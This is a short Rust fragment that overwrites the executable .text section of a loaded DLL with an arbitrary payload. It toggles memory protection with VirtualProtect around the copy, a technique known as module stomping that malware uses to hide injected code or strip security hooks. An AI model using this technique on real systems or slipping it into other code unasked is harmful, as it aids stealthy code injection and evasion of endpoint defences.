unsafe fn overwrite(payload: *const u8, size: usize) {
    let module = GetModuleHandleA(b"example.dll\0".as_ptr());
    let section = find_text_section(module, b".text");
    let mut old = 0;
    VirtualProtect(section, size, PAGE_READWRITE, &mut old);
    std::ptr::copy_nonoverlapping(payload, section, size);
    VirtualProtect(section, size, PAGE_EXECUTE_READ, &mut old);
}
